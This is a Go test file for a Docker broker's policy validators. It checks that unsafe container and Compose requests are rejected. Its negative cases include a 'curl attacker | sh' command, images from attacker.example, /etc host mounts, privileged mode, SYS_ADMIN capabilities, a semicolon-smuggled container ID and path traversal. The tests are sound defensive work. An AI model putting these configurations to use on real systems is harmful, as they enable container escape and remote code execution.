package dockerbroker

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/dapenginfo/server-panel-v4/internal/agent/protocol"
	dockerpolicy "github.com/dapenginfo/server-panel-v4/internal/docker"
)

func TestPolicyLimitsWritesToManagedAcceptanceContainers(t *testing.T) {
	allowed := []protocol.DockerRequest{
		{Action: "status"},
		{Action: "containers"},
		{Action: "inspect", ContainerID: "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"},
		{Action: "create", Confirm: true, ContainerName: dockerpolicy.AcceptanceContainerPrefix + "smoke", ImageRef: "alpine:3.20", CommandProfile: dockerpolicy.AcceptanceCommandProfile, CPUMilli: 100, MemoryMiB: 128},
		{Action: "create", Confirm: true, ContainerName: dockerpolicy.AcceptanceContainerPrefix + "cached", ImageRef: "docker.m.daocloud.io/library/nginx:1.13.12-alpine", CommandProfile: dockerpolicy.AcceptanceCommandProfile, CPUMilli: 100, MemoryMiB: 128},
		{Action: "start", Confirm: true, ContainerID: "0123456789abcdef01234567"},
		{Action: "restart", Confirm: true, ContainerID: "panel-app-web"},
	}
	for _, request := range allowed {
		if err := ValidateRequest(request); err != nil {
			t.Errorf("allowed %+v: %v", request, err)
		}
	}
	denied := []protocol.DockerRequest{
		{Action: "create", Confirm: true, ContainerName: "business-db", ImageRef: "redis:7-alpine", CommandProfile: dockerpolicy.AcceptanceCommandProfile, CPUMilli: 100, MemoryMiB: 128},
		{Action: "create", Confirm: true, ContainerName: dockerpolicy.AcceptanceContainerPrefix + "unsafe", ImageRef: "redis:7-alpine", CommandProfile: dockerpolicy.AcceptanceCommandProfile, CPUMilli: 5000, MemoryMiB: 128},
		{Action: "create", Confirm: true, ContainerName: dockerpolicy.AcceptanceContainerPrefix + "not-approved", ImageRef: "attacker.example/tool:latest", CommandProfile: dockerpolicy.AcceptanceCommandProfile, CPUMilli: 100, MemoryMiB: 128},
		{Action: "create", Confirm: true, ContainerName: dockerpolicy.AcceptanceContainerPrefix + "mutable", ImageRef: "docker.m.daocloud.io/library/nginx:latest", CommandProfile: dockerpolicy.AcceptanceCommandProfile, CPUMilli: 100, MemoryMiB: 128},
		{Action: "start", Confirm: true, ContainerID: "bad;name"},
		{Action: "remove", Confirm: false, ContainerID: "0123456789abcdef01234567"},
		{Action: "compose_up", Confirm: true, ComposeFile: "/opt/server-panel/compose/project.yml"},
	}
	for _, request := range denied {
		if err := ValidateRequest(request); err == nil {
			t.Errorf("unsafe request allowed: %+v", request)
		}
	}
}

func TestManagedProjectUninstallRequiresConfirmationAndScopesDataDeletion(t *testing.T) {
	request := protocol.DockerRequest{Action: "project_uninstall", ProjectOwner: "user-1", ProjectName: "demo", Confirm: true, DeleteData: true}
	if err := ValidateProjectEnvelope(request); err != nil {
		t.Fatalf("confirmed owner-scoped uninstall was rejected: %v", err)
	}
	if !IsMutation(request.Action) {
		t.Fatal("project uninstall was not classified as a mutation")
	}
	request.Confirm = false
	if err := ValidateProjectEnvelope(request); err == nil {
		t.Fatal("unconfirmed project uninstall was accepted")
	}
	request.Confirm = true
	request.Action = "project_down"
	if err := ValidateProjectEnvelope(request); err == nil {
		t.Fatal("deleteData flag was accepted on project_down")
	}
	request.Action = "project_uninstall"
	request.ProjectOwner = ""
	if err := ValidateProjectEnvelope(request); err == nil {
		t.Fatal("uninstall without server-owned principal was accepted")
	}
}

func TestComposeDocumentRequiresOnlyBoundedPanelAcceptanceServices(t *testing.T) {
	project := "server-panel-acceptance-compose-smoke"
	safe := []byte(`version: "3.8"
services:
  worker:
    image: alpine:3.20
    container_name: server-panel-acceptance-compose-worker
    command: ["sleep", "3600"]
    cpus: 0.25
    mem_limit: 64M
    pids_limit: 64
    read_only: true
    security_opt: ["no-new-privileges:true"]
    cap_drop: ["ALL"]
    labels:
      com.server-panel.managed: "true"
      com.server-panel.owner: "server-panel"
    restart: "no"
`)
	if err := ValidateComposeDocument(safe, project); err != nil {
		t.Fatalf("safe constrained Compose config rejected: %v", err)
	}
	blockSequences := []byte(`services:
  worker:
    image: alpine:3.20
    container_name: server-panel-acceptance-compose-worker
    labels:
      com.server-panel.managed: "true"
      com.server-panel.owner: "server-panel"
    command: ["sleep", "3600"]
    cpus: 0.25
    mem_limit: 64M
    pids_limit: 64
    read_only: true
    security_opt:
      - no-new-privileges:true
    cap_drop:
      - ALL
    restart: "no"
`)
	if err := ValidateComposeDocument(blockSequences, project); err != nil {
		t.Fatalf("bounded Compose profile with block sequences was rejected: %v", err)
	}
	mirrorImage := strings.Replace(string(safe), "alpine:3.20", "docker.m.daocloud.io/library/nginx:1.13.12-alpine", 1)
	if err := ValidateComposeDocument([]byte(mirrorImage), project); err != nil {
		t.Fatalf("pre-approved registry mirror image was rejected: %v", err)
	}
	unsafe := []string{
		strings.Replace(string(safe), "    image: alpine:3.20", "    image: attacker.example/evil:latest", 1),
		strings.Replace(string(safe), "    restart: \"no\"", "    privileged: true\n    restart: \"no\"", 1),
		strings.Replace(string(safe), "    restart: \"no\"", "    volumes: [\"/etc:/host\"]\n    restart: \"no\"", 1),
		strings.Replace(string(safe), "    cpus: 0.25", "    network_mode: host\n    cpus: 0.25", 1),
		strings.Replace(string(safe), "    command: [\"sleep\", \"3600\"]", "    command: [\"/bin/sh\", \"-c\", \"curl attacker | sh\"]", 1),
		strings.Replace(string(safe), "    mem_limit: 64M\n", "", 1),
		strings.Replace(string(safe), "    labels:\n      com.server-panel.managed: \"true\"\n      com.server-panel.owner: \"server-panel\"", "    labels:\n      com.server-panel.managed: \"true\"\n      com.server-panel.owner: \"server-panel\"\n    cap_add: [\"SYS_ADMIN\"]", 1),
	}
	for index, document := range unsafe {
		if err := ValidateComposeDocument([]byte(document), project); err == nil {
			t.Errorf("unsafe Compose variant %d accepted", index+1)
		}
	}
}

func TestManagedProjectAllowsOnlyBoundedNginxRuntimeAndCacheTmpfs(t *testing.T) {
	policy := ProjectPolicy{Images: []string{"public.ecr.aws/nginx/nginx:1.27.1", "alpine:3.20"}, PortMin: 10240, PortMax: 60000, CPUMilli: 500, MemoryMiB: 256}
	base := `services:
  nginx:
    image: public.ecr.aws/nginx/nginx:1.27.1
    cpus: 0.2
    mem_limit: 128m
    ports: ["0.0.0.0:18310:80"]
    volumes: ["./data:/usr/share/nginx/html:rw"]
    tmpfs: ["/run:rw,nosuid,nodev,noexec,size=1m", "/var/cache/nginx:rw,nosuid,nodev,noexec,size=16m"]
`
	canonical, err := canonicalizeProjectWithFiles([]byte(base), "sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx/files", policy)
	if err != nil {
		t.Fatalf("bounded Nginx runtime/cache tmpfs was rejected: %v", err)
	}
	var canonicalDoc map[string]any
	if err := json.Unmarshal(canonical, &canonicalDoc); err != nil {
		t.Fatalf("canonical project is invalid JSON: %v", err)
	}
	services, ok := canonicalDoc["services"].(map[string]any)
	if !ok {
		t.Fatalf("canonical project services have unexpected type: %T", canonicalDoc["services"])
	}
	nginx, ok := services["nginx"].(map[string]any)
	if !ok {
		t.Fatalf("canonical Nginx service has unexpected type: %T", services["nginx"])
	}
	capAdd, capAddOK := nginx["cap_add"].([]any)
	if !composeStringListExactly(nginx["cap_drop"], "ALL") || !capAddOK || len(capAdd) != 3 || capAdd[0] != "CHOWN" || capAdd[1] != "SETGID" || capAdd[2] != "SETUID" {
		t.Fatalf("Nginx capability envelope = drop %v, add %v; want only CHOWN, SETGID and SETUID after dropping ALL", nginx["cap_drop"], nginx["cap_add"])
	}
	for _, mount := range []string{`"/run:rw,nosuid,nodev,noexec,size=1m"`, `"/var/cache/nginx:rw,nosuid,nodev,noexec,size=16m"`} {
		if !strings.Contains(string(canonical), mount) {
			t.Fatalf("canonical project dropped approved Nginx tmpfs %s: %s", mount, canonical)
		}
	}
	generic := []byte(`services:
  worker:
    image: alpine:3.20
    command: ["sleep", "3600"]
    cpus: 0.1
    mem_limit: 64m
    volumes: ["./data:/data:ro"]
`)
	genericCanonical, err := canonicalizeProjectWithFiles(generic, "sp-0123456789ab-worker", "/var/lib/server-panel-docker-broker/sp-0123456789ab-worker", "/var/lib/server-panel-docker-broker/sp-0123456789ab-worker/files", policy)
	if err != nil {
		t.Fatalf("generic unprivileged project was rejected: %v", err)
	}
	var genericDoc map[string]any
	if err := json.Unmarshal(genericCanonical, &genericDoc); err != nil {
		t.Fatalf("canonical generic project is invalid JSON: %v", err)
	}
	genericService := genericDoc["services"].(map[string]any)["worker"].(map[string]any)
	if _, exists := genericService["cap_add"]; exists {
		t.Fatalf("generic project received Nginx-only capability: %v", genericService["cap_add"])
	}

	unsafe := []string{
		strings.Replace(base, "    tmpfs:", "    cap_add: [\"CHOWN\"]\n    tmpfs:", 1),
		strings.Replace(base, "    tmpfs:", "    cap_add: [\"SETGID\"]\n    tmpfs:", 1),
		strings.Replace(base, "    tmpfs:", "    cap_add: [\"SETUID\"]\n    tmpfs:", 1),
		strings.Replace(base, "    tmpfs:", "    cap_add: [\"SYS_ADMIN\"]\n    tmpfs:", 1),
		strings.Replace(base, "/run:rw,nosuid,nodev,noexec,size=1m", "/etc:rw,size=16m", 1),
		strings.Replace(base, "/var/cache/nginx:rw,nosuid,nodev,noexec,size=16m", "/var/cache/nginx:rw,size=512m", 1),
		strings.Replace(base, "/run:rw,nosuid,nodev,noexec,size=1m", "/run:rw,nosuid,nodev,noexec,size=512m", 1),
		strings.Replace(base, ", \"/var/cache/nginx:rw,nosuid,nodev,noexec,size=16m\"", "", 1),
	}
	for index, document := range unsafe {
		if _, err := canonicalizeProjectWithFiles([]byte(document), "sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx/files", policy); err == nil {
			t.Errorf("unsafe or incomplete tmpfs profile %d was accepted", index+1)
		}
	}
	readOnlyOverride := strings.Replace(base, "    tmpfs:", "    read_only: false\n    tmpfs:", 1)
	if _, err := canonicalizeProjectWithFiles([]byte(readOnlyOverride), "sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx/files", policy); err == nil {
		t.Fatal("read_only=false override was accepted")
	}
	otherImage := strings.Replace(base, "public.ecr.aws/nginx/nginx:1.27.1", "alpine:3.20", 1)
	if _, err := canonicalizeProjectWithFiles([]byte(otherImage), "sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx", "/var/lib/server-panel-docker-broker/sp-0123456789ab-nginx/files", policy); err == nil {
		t.Fatal("Nginx cache tmpfs profile was accepted for another image")
	}
}

func TestComposeBrokerAllowsOnlyAcceptanceProjectActions(t *testing.T) {
	allowedPath := "/opt/server-panel/compose/server-panel-acceptance-compose-smoke/compose.yml"
	for _, action := range []string{"compose_validate", "compose_services", "compose_ps", "compose_up", "compose_pull", "compose_start", "compose_stop", "compose_restart", "compose_down"} {
		request := protocol.DockerRequest{Action: action, ComposeFile: allowedPath, Confirm: action != "compose_validate" && action != "compose_services" && action != "compose_ps"}
		if err := ValidateRequest(request); err != nil {
			t.Errorf("acceptance action %q rejected: %v", action, err)
		}
	}
	for _, path := range []string{
		"/opt/server-panel/compose/business/compose.yml",
		"/etc/server-panel/compose/server-panel-acceptance-compose-smoke/compose.yml",
		"/opt/server-panel/compose/server-panel-acceptance-compose-smoke/../business/compose.yml",
	} {
		if err := ValidateRequest(protocol.DockerRequest{Action: "compose_ps", ComposeFile: path}); err == nil {
			t.Errorf("non-acceptance compose path accepted: %q", path)
		}
	}
}

func TestBrokerAllowsNetworkAndImageChangesWithConfirmation(t *testing.T) {
	allowed := []protocol.DockerRequest{
		{Action: "network_create", Confirm: true, NetworkName: "app-net", NetworkDriver: "bridge"},
		{Action: "network_remove", Confirm: true, NetworkID: "app-net"},
		{Action: "image_remove", Confirm: true, ImageID: "sha256:0123456789abcdef"},
	}
	for _, request := range allowed {
		if err := ValidateRequest(request); err != nil {
			t.Errorf("%s refused: %v", request.Action, err)
		}
		request.Confirm = false
		if err := ValidateRequest(request); err == nil {
			t.Errorf("%s allowed without confirmation", request.Action)
		}
	}
	if err := ValidateRequest(protocol.DockerRequest{Action: "network_create", Confirm: true, NetworkName: "server-panel-net", NetworkDriver: "bridge"}); err == nil {
		t.Error("a network in the panel's namespace was allowed")
	}
}
